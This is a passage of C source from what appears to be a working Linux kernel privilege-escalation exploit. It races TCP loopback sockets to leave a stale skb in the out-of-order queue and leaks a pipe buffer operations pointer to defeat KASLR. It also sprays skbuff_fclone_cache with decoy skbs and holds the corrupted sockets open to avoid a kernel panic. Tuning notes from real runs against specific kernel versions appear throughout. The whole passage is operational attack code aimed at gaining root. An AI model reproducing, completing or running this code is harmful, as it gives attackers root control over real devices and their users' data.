				cts.tv_nsec = (long)((cool_ms % 1000UL) * 1000000UL);
				(void)nanosleep(&cts, NULL);
			}
		}
		{
			/* Keep every sweep point at or above the configured base
			 * (35 us): 2.4.7 logs showed sb<35 candidates converted
			 * 0/14 to root while sb>=35 converted 2/5 (and 34/79 in
			 * older runs), and sb=10/15 also tripped the timing_try
			 * late-send check on every round (~105 ms/round instead
			 * of ~30 ms).  Use 16 unique points 35..110 us. */
			static const int sweep_us[16] = {
				0, 5, 10, 15, 20, 25, 30, 35,
				40, 45, 50, 55, 60, 65, 70, 75
			};
			int si = (int)((attempt - 1U) % 16U);
			int stage_idx = (int)(config->port_offset / 32U);
			int extra = attempt > 16U ? 2 : 0;
			int64_t sb;

			/* Alternate sweep order on odd stages and shift the
			 * second 16 attempts by +2 us so attempt order and
			 * send_before stay decoupled (32 half-step points). */
			if (stage_idx & 1)
				si = 15 - si;
			sb = (int64_t)g_storm_send_before_ns +
				(int64_t)(sweep_us[si] + extra) * INT64_C(1000);

			if (sb < INT64_C(35000))
				sb = INT64_C(35000);
			__atomic_store_n(&g_storm_attempt_send_before_ns,
					 (uint64_t)sb, __ATOMIC_RELEASE);
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		distinct_futex_wake(&old.go);
		if (g_storm_enabled &&
		    !distinct_wait_nonzero(&old.storm_armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		{
			unsigned int morph_delay_us = config->delay_us;

			if (g_storm_enabled) {
				uint64_t sb_attempt = __atomic_load_n(
					&g_storm_attempt_send_before_ns,
					__ATOMIC_ACQUIRE);
				uint64_t sb = sb_attempt != 0 ?
					sb_attempt : g_storm_send_before_ns;
				uint64_t after_us = (sb + UINT64_C(999)) /
					UINT64_C(1000) + 20U;

				if (after_us > morph_delay_us &&
				    after_us <= UINT64_C(10000))
					morph_delay_us = (unsigned int)after_us;
			}
			busy_wait_us(morph_delay_us);
		}
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
		morph_ns = monotonic_ns();
		morphed = true;
		result->quarantine_required = true;
		{
			int defer_zero = 0;
			(void)setsockopt(victim_fd, IPPROTO_TCP, TCP_DEFER_ACCEPT,
					 &defer_zero, sizeof(defer_zero));
		}
#if defined(PHONE_MEMBARRIER) || defined(PHONE_MPROTECT)
		atomic_store_explicit(&old.mb_start, 1,
				      memory_order_release);
#endif
		start_ns = monotonic_ns() + config->lead_ns;
		deadline_ns = deadline_after_ms(LANE_CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		if (q_lane.listener_mode && q_lane.accepted_fd >= 0) {
			if (q_fd >= 0)
				close(q_fd);
			q_fd = q_lane.accepted_fd;
			q_lane.accepted_fd = -1;
		}
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v && victim_ooo != 0U;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		fprintf(stderr,
			"RACEGATE a=%u ooo=%u vd=%d ps=%d pi=%d conn=%d lbv=%d qe=%d ve=%d\n",
			attempt, victim_ooo, q_lane.v_done ? 1 : 0,
			q_lane.peer_inflight_sampled ? 1 : 0,
			q_lane.peer_inflight_at_v ? 1 : 0,
			connected ? 1 : 0, q_lane.l_before_v ? 1 : 0,
			q_lane.final_error, v_lane.final_error);
		fprintf(stderr,
			"RACETIME a=%u old_start=%llu old_end=%llu old_ns=%llu morph=%llu v_send=%llu v_from_start=%llu\n",
			attempt,
			(unsigned long long)old.send_start_ns,
			(unsigned long long)old.send_end_ns,
			(unsigned long long)(old.send_end_ns >=
				old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0),
			(unsigned long long)morph_ns,
			(unsigned long long)q_lane.v_send_ns,
			(unsigned long long)(q_lane.v_send_ns >=
				q_lane.start_ns ?
				q_lane.v_send_ns - q_lane.start_ns : 0));
		result->q_lane_cpu = q_lane.actual_cpu;
		fprintf(stderr,
			"RACELANE a=%u q_start=%llu q_conn_start=%llu q_conn_ret=%llu q_connected=%llu q_early_l=%zd q_early_v=%zd q_late_l=%zd q_late_v=%zd v_start=%llu v_conn_start=%llu v_conn_ret=%llu v_connected=%llu qcpu=%d vcpu=%d\n",
			attempt,
			(unsigned long long)q_lane.start_ns,
			(unsigned long long)q_lane.connect_start_ns,
			(unsigned long long)q_lane.connect_return_ns,
			(unsigned long long)q_lane.connected_ns,
			q_lane.early_l, q_lane.early_v,
			q_lane.late_l, q_lane.late_v,
			(unsigned long long)v_lane.start_ns,
			(unsigned long long)v_lane.connect_start_ns,
			(unsigned long long)v_lane.connect_return_ns,
			(unsigned long long)v_lane.connected_ns,
			q_lane.actual_cpu, v_lane.actual_cpu);
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0)
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0)
				distinct_quarantine(
					"old child-purge completion failed", false);
#ifdef PHONE_CHILD_OLD
#ifndef PHONE_OLD_HOLD
			if (old_pid > 0) {
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
			fprintf(stderr,
				"RACEDONE a=%u old_ns=%llu old_end=%llu v_send=%llu q_connected=%llu v_connected=%llu\n",
				attempt,
				(unsigned long long)(old.send_end_ns >= old.send_start_ns ?
					old.send_end_ns - old.send_start_ns : 0),
				(unsigned long long)old.send_end_ns,
				(unsigned long long)q_lane.v_send_ns,
				(unsigned long long)q_lane.connected_ns,
				(unsigned long long)v_lane.connected_ns);
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		if (usable_gate && post_info_error == 0 && rmem_error == 0 &&
		    (victim_rmem != 0U || victim_backlog != 0U)) {
			const char *rpe = getenv("ROOT_POLL_MS");
			unsigned long poll_ms = rpe != NULL && rpe[0] != '\0' ?
				strtoul(rpe, NULL, 0) : 2UL;
			uint64_t poll_end;
			uint64_t poll_start;

			if (poll_ms == 0UL)
				poll_ms = 1UL;
			if (poll_ms > 500UL)
				poll_ms = 500UL;
			poll_end = monotonic_ns() +
				(uint64_t)poll_ms * UINT64_C(1000000);
			poll_start = monotonic_ns();
			while (monotonic_ns() < poll_end && interrupted == 0) {
				unsigned int pr = 0, pb = 0;
				cpu_relax_local();
				if (read_socket_meminfo(victim_fd, &pr, &pb) != 0)
					break;
				if (pr == 0U && pb == 0U) {
					victim_rmem = pr;
					victim_backlog = pb;
					break;
				}
			}
			fprintf(stderr, "RACEPOLL a=%u waited_us=%llu rmem=%u bl=%u\n",
				attempt,
				(unsigned long long)((monotonic_ns() - poll_start) / 1000U),
				victim_rmem, victim_backlog);
		}
		{
			int oerr = -1; socklen_t olen = sizeof(oerr);
			struct tcp_info oi; socklen_t oisz = sizeof(oi);
			unsigned int ost = 999;
#ifdef PHONE_CHILD_OLD
			int ofd = -1;
#else
			int ofd = old.fd;
#endif
			if (ofd >= 0) {
				memset(&oi, 0, sizeof(oi));
				(void)getsockopt(ofd, SOL_SOCKET, SO_ERROR, &oerr, &olen);
				(void)getsockopt(ofd, IPPROTO_TCP, TCP_INFO, &oi, &oisz);
				ost = oi.tcpi_state;
			}
			fprintf(stderr, "RACEOLD a=%u state=%u err=%d old_err=%d ooo_after=%u\n",
				attempt, ost, oerr,
				atomic_load_explicit(&old.error, memory_order_acquire),
				victim_ooo_after);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after != 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		fprintf(stderr,
			"RACEPOST a=%u pooo=%u rmem=%u bl=%u pie=%d rme=%d root=%d mb=%lu mp=%lu mbr=%d mbe=%d\n",
			attempt, victim_ooo_after, victim_rmem,
			victim_backlog, post_info_error, rmem_error,
			root_gate ? 1 : 0,
			(unsigned long)atomic_load_explicit(&old.mb_count,
							    memory_order_relaxed),
			(unsigned long)atomic_load_explicit(&old.mp_count,
							    memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_ready,
					     memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_error,
					     memory_order_relaxed));
		usable_gate = root_gate;
		if (!usable_gate) {
			goto safe_round_done;
		}

		result->hazardous = true;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		/* Park a duplicate of the hazardous victim socket in the
		 * keeper process.  If the exploit is later SIGKILLed, its
		 * fd-table teardown then only drops the parent's reference
		 * and never runs __tcp_close() on a socket whose OOO tree
		 * (or receive queue) still points at a stale skb. */
		keeper_hold_fd(victim_fd);
#ifdef PHONE_CHILD_OLD
		result->old_fd = -1;
#else
		result->old_fd = old.fd;
#endif
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		return 0;

safe_round_done:
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
#ifdef PHONE_CHILD_OLD
#ifdef PHONE_OLD_HOLD
			atomic_store_explicit(&old.mb_stop, 1,
					      memory_order_release);
#else
			if (old_pid > 0) {
				(void)kill(old_pid, SIGKILL);
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS)
				distinct_quarantine("retained-round array exhausted",
						    false);
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
#ifdef PHONE_CHILD_OLD
			result->held[held].old_fd = -1;
#else
			result->held[held].old_fd = old.fd;
#endif
			/* These morphed sockets are abandoned on purpose:
			 * closing one with a dangling race tree would purge it
			 * and panic.  Hand duplicates to the keeper so process
			 * exit/kill cannot drop the last reference. */
			keeper_hold_fd(victim_fd);
			keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
			keeper_hold_fd(old.fd);
#endif
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
#ifndef PHONE_CHILD_OLD
		if (old_started && old.fd >= 0)
			close(old.fd);
#endif
	}
	return stopping() ? ETIMEDOUT : EAGAIN;
}

#undef old

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t ops_base = g_prof.leak_use_vmsplice ?
		g_prof.sym_user_page_pipe_buf_ops :
		g_prof.sym_anon_pipe_buf_ops;
	uint64_t displacement;

	if (ops_base == 0 || leaked_ops < ops_base)
		return false;
	displacement = leaked_ops - ops_base;
	if (displacement < g_prof.slide_min ||
	    displacement >= g_prof.slide_max ||
	    (displacement & (g_prof.slide_align - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	fprintf(success ? stdout : stderr,
		"QUARANTINE success=%u reason=%s; hazardous descriptors retained\n",
		success ? 1U : 0U, reason);
	fflush(stdout);
	fflush(stderr);
#ifndef PHONE_SAFE
	sync();
	reboot(RB_POWER_OFF);
#endif
	for (;;)
		pause();
}


#define FULL_LEAK_MAX_STAGES 16U
#define FULL_FINAL_MAX_STAGES 24U
#define FULL_GATE_ATTEMPTS_PER_STAGE 4U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
/* Clean-fill guards armed on q_cpu immediately before the race.  The
 * skbuff_fclone_cache is shared with every TCP skb on the device, and
 * quarantined failed rounds retain live V/L skbs in some of its partial
 * slabs.  Allocating well over the cache's free-object count on q_cpu right
 * before each race attempt guarantees the active slab at race time is
 * a fresh slab containing only our guard skbs, not a leftover partial
 * slab poisoned by retained skbs from earlier attempts.  Those guards
 * are drained before Q is closed, so the stale node's slab becomes
 * fully owned by post-gate guards and can be discarded to buddy. */
#define FULL_FLUSH_GUARD_COUNT 16384U
#define FULL_FLUSH_GUARD_MAX   32768U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS (((FULL_FLUSH_GUARD_MAX > FULL_GUARD_COUNT ? \
	FULL_FLUSH_GUARD_MAX : FULL_GUARD_COUNT) + 63U) / 64U)
#ifndef FULL_LEAK_LOST_SIZE
#define FULL_LEAK_LOST_SIZE 80U
#endif
#ifndef FULL_LEAK_AUX_B_SIZE
#define FULL_LEAK_AUX_B_SIZE OOO_LEN
#endif
#define FULL_LEAK_PIPE_COUNT 384U
#define FULL_LEAK_PIPE_SIZE 131072U
#define FULL_LEAK_RETIRED_PIPE_SIZE 16384

/* 6.18.21 (arm64): calibrated working delay is 300 us; env DELAY_US
 * overrides every stage for on-device tuning. */
static unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	/* 6.6.139: FILTER_PAY is capped at 614 by optmem_max=20480
	 * (4096 PAY_OFFSET loads => 16384 eBPF insns > 20KB).  614 loads
	 * add ~25us; sweep small delays around 30% of filter time.
	 * Index 0 is also base_config.delay_us for Stage B/C. */
	8U, 6U, 10U, 4U, 12U, 2U, 14U, 16U,
	18U, 20U, 24U, 28U, 32U, 40U, 50U, 60U
};


#define DECOY_MAX_PAIRS 8192U
#define DECOY_MAX_CPUS 16U
/* The guard-drain phase can leave thousands of free objects in
 * skbuff_fclone_cache spread over the per-CPU caches/partial lists,
 * especially after several failed race attempts kept hazardous sockets
 * alive in slabs of their own.  Allocate enough valid one-node OOO decoy
 * skbs to consume all of them: if the kmalloc-512 spray (or the Stage A B
 * send) missed the stale fclone slot, a decoy B skb_s2 then occupies it as
 * a valid one-node rbtree root instead of a freed SLUB object whose
 * rbnode.parent_color holds the coded freelist pointer.
 *
 * Allocation notes (validated with tmp/probe_decoy_v7.c):
 *  - A zero-window design that queued L during prepare and B at fire
 *    time coalesces B into the already-queued L skb; the split then
 *    happens on the CPU that opens the window, and draining dummy fill
 *    bytes frees fclone objects into that CPU's freelist first, so the
 *    decoy allocations only recycle those objects and never reach the
 *    stale slot.  Instead decoy pairs stay idle (window fully open) and
 *    decoy_fire sends L then B on the target CPU: the L skb is allocated
 *    on that CPU, TCP splits/delivers there, and B arrives as an OOO
 *    node carried by an fclone object allocated on the same CPU.
 *  - An out-of-order L/B split needs L to be a whole multiple of the
 *    sender MSS so that the B segment is not merged into an L segment
 *    (which the socket filter would drop).  The listener advertises a
 *    small MSS (TCP_MAXSEG) so several L segments plus B still fit in
 *    the initial congestion window: each segment's L skb (and the split
 *    fragments) allocates fresh fclone objects on the pinned CPU.
 *  - decoy_fire_b concentrates most B allocations on the stale object's
 *    CPU (q_cpu).  Spreading 1536 allocations as 192/CPU did not cover
 *    the per-CPU partial lists left behind by failed attempts, and a
 *    stale slot in a still-cached partial slab then panicked in rb_next.
 *  - Decoy sockets bind their local ports from a dedicated range
 *    (10000..19999) instead of ephemeral ports (32768..60999): race
 *    victim/q ports with PORT_SHIFT >= 9000 live in the ephemeral range,
 *    so decoy sockets used to collide with race port binds, and a shared
 *    listener keeps total port usage at count+1. */
#define DECOY_PER_CPU_DEFAULT 192U
/* 6144 pairs / 8 CPUs = 768 B skbs per CPU.  Honor 6.6.139's
 * skbuff_fclone_cache per-CPU partial chain holds at most
 * cpu_partial_slabs=4 slabs (~128 free objects) plus the 32-slot active
 * slab, so 768 fresh B allocations per CPU drains all pre-existing free
 * objects; 6144 total also exceeds the observed 500-1900 cache-wide free
 * objects while keeping the L arm phase (~77 ms) well below TCP's RTO. */
#define DECOY_PAIRS_DEFAULT 6144U
#define DECOY_PORT_BASE 4000U
#define DECOY_PORT_END 19999U
#define DECOY_FOCUS_REST_DIV 8U
#define DECOY_RCVBUF 8192
#define DECOY_MSS 512
#define DECOY_MAX_SEGMENTS 9U

static cpu_set_t g_decoy_allowed_cpus;
static bool g_decoy_allowed_cpus_valid;

static bool decoy_enabled(void)
{
	const char *e = getenv("DECOY");

	return e == NULL || e[0] == '\0' || atoi(e) != 0;
}

/* Decoy receivers only need to drop the gap-creating 'L' segment and
 * accept the trailing 'B' segment.  The race's 4000-insn hot filter is
 * not needed here and would only slow the decoy phases down.  Accepted TCP
 * sockets inherit sk_filter from the listening socket, so this filter is
 * attached once per worker listener instead of per-pair (saving 6144
 * SO_ATTACH_FILTER calls and BPF program allocations/JITs per pool).
 * Socket filters see skb->data at the TCP header; offset 40 is payload[8]
 * for both L (single MSS) and B (64 bytes) when the TCP header has
 * timestamps.  Deriving the header length and checking at least 9 payload
 * bytes first keeps SYN/ACK-only segments (including option-bearing SYNs)
 * from ever matching or faulting the byte load. */
static int decoy_attach_drop_l(int descriptor)
{
	struct sock_filter insns[] = {
		/* A = ((tcp[12] & 0xf0) >> 2) = TCP header length in bytes */
		BPF_STMT(BPF_LD | BPF_B | BPF_ABS, 12),
		BPF_STMT(BPF_ALU | BPF_AND | BPF_K, 0xf0),
		BPF_STMT(BPF_ALU | BPF_RSH | BPF_K, 2),
		/* Header > 40 bytes: never a decoy L/B segment; accept. */
		BPF_JUMP(BPF_JMP | BPF_JGT | BPF_K, 40, 7, 0),
		BPF_STMT(BPF_MISC | BPF_TAX, 0),
		BPF_STMT(BPF_LD | BPF_W | BPF_LEN, 0),
		BPF_STMT(BPF_ALU | BPF_SUB | BPF_X, 0),
		/* Fewer than 9 payload bytes: accept (SYN/ACK/pure ACK). */
		BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 9, 0, 3),
		BPF_STMT(BPF_LD | BPF_B | BPF_ABS, 40),
		BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 'L', 0, 1),
		BPF_STMT(BPF_RET | BPF_K, 0),
		BPF_STMT(BPF_RET | BPF_K, 0xffffffff),
	};
	struct sock_fprog program = {
		.len = (unsigned short)(sizeof(insns) / sizeof(insns[0])),
		.filter = insns,
	};

	return setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER,
			  &program, sizeof(program));
}

static void decoy_capture_allowed_cpus(void)
{
	CPU_ZERO(&g_decoy_allowed_cpus);
	g_decoy_allowed_cpus_valid =
		sched_getaffinity(0, sizeof(g_decoy_allowed_cpus),
				  &g_decoy_allowed_cpus) == 0;
}

struct decoy_set {
	unsigned int count;
	unsigned int sent;
	unsigned int ooo;
	unsigned int err_pairs;
	unsigned int incomplete_count;
	unsigned int per_cpu;
	unsigned int l_len;
	unsigned int mss;
	int ncpu;
	int cpus[DECOY_MAX_CPUS];
	bool incomplete;
	unsigned char *failed;
	struct pair *pairs;
	unsigned int *llens;
};

static void decoy_init(struct decoy_set *d)
{
	memset(d, 0, sizeof(*d));
}

static unsigned int decoy_init_cpus(struct decoy_set *d)
{
	int c;

	d->ncpu = 0;
	if (g_decoy_allowed_cpus_valid) {
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &g_decoy_allowed_cpus))
				d->cpus[d->ncpu++] = c;
		}
	}
	if (d->ncpu == 0) {
		cpu_set_t allowed;

		CPU_ZERO(&allowed);
		if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
			for (c = 0; c < 8 &&
				    d->ncpu < (int)DECOY_MAX_CPUS; c++)
				d->cpus[d->ncpu++] = c;
			return (unsigned int)d->ncpu;
		}
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &allowed))
				d->cpus[d->ncpu++] = c;
		}
	}
	return (unsigned int)d->ncpu;
}

static int decoy_pick_cpu(int old_cpu, int morph_cpu, int v_cpu, int q_cpu)
{
	int c;

	if (!affinity_effective())
		return q_cpu;
	for (c = 0; c < 8; c++) {
		cpu_set_t set;

		if (c == old_cpu || c == morph_cpu || c == v_cpu || c == q_cpu)
			continue;
		CPU_ZERO(&set);
		CPU_SET(c, &set);
		if (sched_setaffinity(0, sizeof(set), &set) == 0)
			return c;
	}
	return q_cpu;
}

/* Decoy sockets bind local ports from a dedicated non-ephemeral range so
 * they never collide with race ports (20000+PORT_SHIFT, which overlap the
 * kernel ephemeral range 32768..60999 when PORT_SHIFT >= 9000). */
struct decoy_port_cursor {
	atomic_uint next;
	uint32_t addr;
};

static atomic_uint g_decoy_alias_seq;

static uint32_t decoy_alias_addr(unsigned int alias_seq)
{
	unsigned int seed =
		((unsigned int)getpid() * 1103515245U) ^
		(unsigned int)(monotonic_ns() >> 20) ^
		(alias_seq * 2654435761U);

	return htonl(0x7f000000U | (2U + (seed % 249U)));
}

static int decoy_bind_port(int fd, struct decoy_port_cursor *cursor,
			   uint16_t *port_out)
{
	const unsigned int span = DECOY_PORT_END - DECOY_PORT_BASE + 1U;
	struct sockaddr_in local;
	unsigned int tries = span;

	while (tries--) {
		unsigned int raw = atomic_fetch_add_explicit(
			&cursor->next, 1U, memory_order_relaxed);
		uint16_t port = (uint16_t)(DECOY_PORT_BASE +
					   ((raw - DECOY_PORT_BASE) % span));

		memset(&local, 0, sizeof(local));
		local.sin_family = AF_INET;
		local.sin_addr.s_addr = cursor->addr;
		local.sin_port = htons(port);
		if (bind(fd, (struct sockaddr *)&local, sizeof(local)) == 0) {
			*port_out = port;
			return 0;
		}
		if (errno != EADDRINUSE && errno != EACCES &&
		    errno != EPERM)
			return -errno;
	}
	return -EADDRINUSE;
}

/* Each worker opens its own listener on a unique port from the shared
 * atomic decoy cursor, keeping tx/rx strictly matched without a shared
 * accept queue.  A 6144-pair pool consumes 6144 + nthreads ports from the
 * dedicated 4000..19999 range and leaves race ports (20000+) untouched. */
static int decoy_open_listener(struct sockaddr_in *address_out,
			       struct decoy_port_cursor *cursor)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(address);
	uint16_t port;
	int listener;
	int error_number = 0;
	int rcvbuf = DECOY_RCVBUF;

	listener = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (listener < 0)
		return -errno;
	if (set_integer_option(listener, SOL_SOCKET, SO_REUSEADDR, 1) != 0 ||
	    set_integer_option(listener, SOL_SOCKET, SO_RCVBUF, rcvbuf) != 0 ||
	    set_integer_option(listener, IPPROTO_TCP, TCP_MAXSEG,
			       DECOY_MSS) != 0) {
		error_number = errno;
		goto failure;
	}
	error_number = decoy_bind_port(listener, cursor, &port);
	if (error_number != 0)
		goto failure;
	if (listen(listener, 128) != 0 ||
	    decoy_attach_drop_l(listener) != 0 ||
	    getsockname(listener, (struct sockaddr *)&address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = cursor->addr;
	*address_out = address;
	return listener;

failure:
	close(listener);
	return error_number != 0 ? error_number : EINVAL;
}

/* Start a nonblocking loopback connect.  The handshake itself is completed
 * in the listener's accept queue, so accept_until() below is the only wait
 * needed; re-entering connect() just to observe EISCONN costs a second
 * ~100 us network-stack traversal per pair. */
static int decoy_connect_start(int descriptor,
			       const struct sockaddr *address,
			       socklen_t address_length)
{
	unsigned int attempts = 0;

	for (;;) {
		int result = connect(descriptor, address, address_length);

		if (result == 0)
			return 0;
		if (errno == EISCONN || errno == EINPROGRESS ||
		    errno == EALREADY)
			return 0;
		if (errno == EINTR && interrupted == 0 && ++attempts < 8U)
			continue;
		return errno != 0 ? errno : EINVAL;
	}
}

/* Establish one idle decoy connection on the worker listener.  The listener
 * already carries the inherited drop-L filter; filter_state tracks whether
 * the kernel actually propagated it to accepted sockets (once per worker)
 * and falls back to a per-socket attach only if it did not.  Compute the
 * per-pair L length so that L consists of whole MSS-sized segments and B
 * stays a separate final segment within both the peer receive window and
 * the sender's initial congestion window. */
static int decoy_make_pair(const struct sock_filter *filter,
			   int listener, const struct sockaddr_in *address,
			   struct decoy_port_cursor *cursor,
			   struct pair *pair, unsigned int *l_len_out,
			   unsigned int *mss_out, int *filter_state)
{
	struct tcp_info info;
	socklen_t info_size = sizeof(info);
	uint16_t local_port;
	int accepted;
	int error_number = 0;
	unsigned int max_win_seg, max_cwnd_seg, nseg;

	(void)filter;
	pair->tx = -1;
	pair->rx = -1;
	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (pair->tx < 0)
		return -errno;
	if (set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	error_number = decoy_bind_port(pair->tx, cursor, &local_port);
	if (error_number != 0)
		goto failure_pair;
	error_number = decoy_connect_start(
		pair->tx, (const struct sockaddr *)address, sizeof(*address));
	if (error_number != 0)
		goto failure_pair;
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		goto failure_pair;
	}
	pair->rx = accepted;
	if (set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	if (filter_state != NULL) {
		if (*filter_state == 0) {
			struct sock_filter check[16];
			socklen_t check_len = sizeof(check);

			if (getsockopt(pair->rx, SOL_SOCKET, SO_GET_FILTER,
				       check, &check_len) == 0 && check_len != 0)
				*filter_state = 1;
			else
				*filter_state = -1;
		}
		if (*filter_state < 0) {
			error_number = decoy_attach_drop_l(pair->rx);
			if (error_number != 0)
				goto failure_pair;
		}
	} else {
		error_number = decoy_attach_drop_l(pair->rx);
		if (error_number != 0)
			goto failure_pair;
	}
	memset(&info, 0, sizeof(info));
	if (getsockopt(pair->tx, IPPROTO_TCP, TCP_INFO, &info,
		       &info_size) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	if (info.tcpi_snd_mss < 128U || info.tcpi_snd_mss > 2040U ||
	    info.tcpi_snd_wnd < info.tcpi_snd_mss + OOO_LEN ||
	    info.tcpi_snd_cwnd < 2U) {
		fprintf(stderr,
			"DECOY_PAIR_BAD_GEOM wnd=%u mss=%u cwnd=%u\n",
			info.tcpi_snd_wnd, info.tcpi_snd_mss,
			info.tcpi_snd_cwnd);
		error_number = EINVAL;
		goto failure_pair;
	}
	/* A single MSS-sized L segment creates the out-of-order gap for
	 * the following B segment; keeping L short keeps the L->B phase
	 * short and leaves the retransmit timer far from expiry. */
	max_win_seg = (info.tcpi_snd_wnd - OOO_LEN) / info.tcpi_snd_mss;
	max_cwnd_seg = (unsigned int)info.tcpi_snd_cwnd - 1U;
	nseg = max_win_seg < max_cwnd_seg ? max_win_seg : max_cwnd_seg;
	if (nseg > 1U)
		nseg = 1U;
	if (nseg == 0U) {
		error_number = EINVAL;
		goto failure_pair;
	}
	*l_len_out = nseg * info.tcpi_snd_mss;
	if (mss_out != NULL)
		*mss_out = info.tcpi_snd_mss;
	return 0;

failure_pair:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	pair->rx = -1;
	pair->tx = -1;
	return error_number != 0 ? error_number : EINVAL;
}

static void decoy_free_arrays(struct decoy_set *d)
{
	free(d->pairs);
	free(d->failed);
	free(d->llens);
	d->pairs = NULL;
	d->failed = NULL;
	d->llens = NULL;
}

struct decoy_build_arg {
	const struct sock_filter *filter;
	struct pair *out_pairs;
	unsigned int *out_llens;
	unsigned int want;
	unsigned int count;
	unsigned int l_len;
	unsigned int min_mss;
	struct decoy_port_cursor *cursor;
	int filter_state;
	int cpu;
	int error;
};

static void *decoy_build_worker(void *opaque)
{
	struct decoy_build_arg *a = opaque;
	struct sockaddr_in listen_address;
	int listener;

	if (a->cpu >= 0)
		(void)pin_current_thread(a->cpu);
	listener = decoy_open_listener(&listen_address, a->cursor);
	if (listener < 0) {
		a->error = -listener;
		return NULL;
	}
